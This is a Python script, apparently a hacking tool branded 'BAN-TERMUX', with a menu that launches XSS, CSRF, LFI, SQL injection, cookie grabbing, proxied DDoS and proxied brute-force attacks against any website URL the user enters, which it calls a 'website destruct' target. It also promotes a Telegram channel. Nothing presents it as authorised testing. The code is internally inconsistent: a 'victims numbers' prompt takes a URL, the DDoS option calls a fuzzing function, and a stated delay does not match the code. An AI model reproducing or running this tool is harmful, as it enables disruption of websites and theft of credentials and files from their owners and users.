from tests import xss_attack, csrf_attack, fuzzing_attack
import requests
from termcolor import colored
import random
import time
import socket
import threading
from tests import ddos_attack_with_proxies
from tests import (
    detect_vulnerability,
    get_cookies,
    lfi_test,
    ddos_attack_with_proxies,
    bruteforce_attack_with_proxies,
    advanced_sql_injection_test,
    xss_attack,
    csrf_attack,
    fuzzing_attack,
)

# Liste de proxies à utiliser
PROXY_LIST = ["http://proxy1", "http://proxy2", "http://proxy3"]

def afficher_menu():
    print(colored("""
    ****************************************
    * ☠️ 𝗪𝗘𝗟𝗖𝗢𝗠𝗘 𝗧𝗢 𝗕𝗔𝗡-𝗧𝗘𝗥𝗠𝗨𝗫 🎭 *
    ****************************************
    """, "blue"))
    print(colored("""
    ****************************************
    *          natsu-ban                 ✦
    * Max of reported in account victims ✦
    *
    * 1. enter victims numbers         *
    * 2. Join our channal  Telegram    *
    * 3. attack off XSS                 *
    * 4. attaque of CSRF               *
    * 5. attaque VPS link web          *
    ****************************************
    """, "green", attrs=["bold", "underline"]))

def main():
    afficher_menu()
    choix = input(colored("choice an option (1, 2, 3, 4, 5) : ", "green"))
    
    if choix == "1":
        url = input("enter number : ")
        if validate_url(url):
            print(f"training wait for {url}...\n")
            run_tests(url)
        else:
            print(colored("number invalide. enter a real number.", "red"))
    elif choix == "2":
        print("Redirection vers le canal Telegram...")
        open_telegram_channel()
    elif choix == "3":
        url = input("Enter l'URL of website destruct: ")
        if validate_url(url):
            print(f"process of attack XSS in {url}...\n")
            xss_attack(url)
        else:
            print(colored("URL invalide. pls enter a URL valable.", "red"))
    elif choix == "4":
        url = input("Enter l'URL of website destruct: ")
        if validate_url(url):
            print(f"process of attack CSRF in {url}...\n")
            csrf_attack(url)
        else:
            print(colored("URL invalide. pls enter a URL valable.", "red"))
    elif choix == "5":
        url = input("Enter l'URL of website destruct: ")
        if validate_url(url):
            print(f"process of attack Ddos in {url}...\n")
            fuzzing_attack(url)
        else:
            print(colored("URL invalide. pls enter a URL valable.", "red"))
    else:
        print(colored("Option invalide. trying again..", "red"))
        main()

def validate_url(url):
    """
    Vérifie si l'URL fournie est valide.
    """
    try:
        response = requests.get(url, timeout=5)
        return response.status_code == 200
    except requests.RequestException:
        return False

def open_telegram_channel():
    """
    Ouvre le lien du canal Telegram.
    """
    try:
        import os
        os.system("xdg-open https://t.me/NatsuetDentsu")
    except Exception as e:
        print(colored(f"Erreur lors de l'ouverture de Telegram : {e}", "red"))

def run_tests(url):
    print(colored("[WARNING⚠️ ⚠️] Début de l'injection ...", "cyan"))

    # Détection de vulnérabilités
    try:
        if detect_vulnerability(url):
            print(colored("[+] Vulnérabilité done.", "green"))
        else:
            print(colored("[RAPPORT ☣️] no vulnérabilités détected.", "red"))
    except Exception as e:
        print(colored(f"Erreur lors de la détection de vulnérabilité : {e}", "red"))

    # Récupération de cookies
    try:
        cookies = get_cookies(url)
        if cookies:
            print(colored(f"[+] Cookies trouvés : {cookies}", "green"))
    except Exception as e:
        print(colored(f"Erreur lors de la récupération des cookies : {e}", "red"))

    # Test d'inclusion de fichier local (LFI)
    try:
        lfi_result = lfi_test(url)
        if lfi_result:
            print(colored(f"[+] Contenu du fichier : {lfi_result}", "green"))
        else:
            print(colored("[NATSUTECH] Test LFI échoué.", "red"))
    except Exception as e:
        print(colored(f"Erreur lors du test LFI : {e}", "red"))

    # Lancement de l'attaque DDoS
    try:
        ddos_thread = threading.Thread(target=ddos_attack_with_proxies, args=(url,))
        ddos_thread.start()
        ddos_thread.join()
    except Exception as e:
        print(colored(f"Erreur lors de l'attaque DDoS : {e}", "red"))

    # Test d'injection SQL avancée
    try:
        advanced_sql_injection_test(url)
    except Exception as e:
        print(colored(f"Erreur lors du test SQL avancé : {e}", "red"))

    # Délai de 10 secondes pour l'attaque bruteforce
    print(colored("[*] Attente de 5 secondes avant de commencer l'attaque brute force...", "yellow"))
    time.sleep(10)  # Délai de 10 secondes

    # Test de bruteforce avec proxy (Exécuté en dernier)
    try:
        print(colored("[ＷＡＲＮＩＮＧ⚠️] Démarrage de l'attaque brute force...", "yellow"))
        bruteforce_result = bruteforce_attack_with_proxies(url, chars="ab", max_length=3)
        if bruteforce_result:
            print(colored(f"[✦] Bruteforce réussi avec : {bruteforce_result}", "green"))
        else:
            print(colored("[-] Bruteforce échoué.", "red"))
    except Exception as e:
        print(colored(f"Erreur lors de l'attaque bruteforce : {e}", "red"))

    # Lancer les attaques CSRF et Fuzzing
    try:
        print(colored("[DENTSUTECH] Lancement des attaques supplémentaires...", "yellow"))
        csrf_attack(url)
        fuzzing_attack(url)
    except Exception as e:
        print(colored(f"Erreur lors des attaques supplémentaires : {e}", "red"))

    print(colored("[*] Tests finish.", "cyan"))

if __name__ == "__main__":
    main()
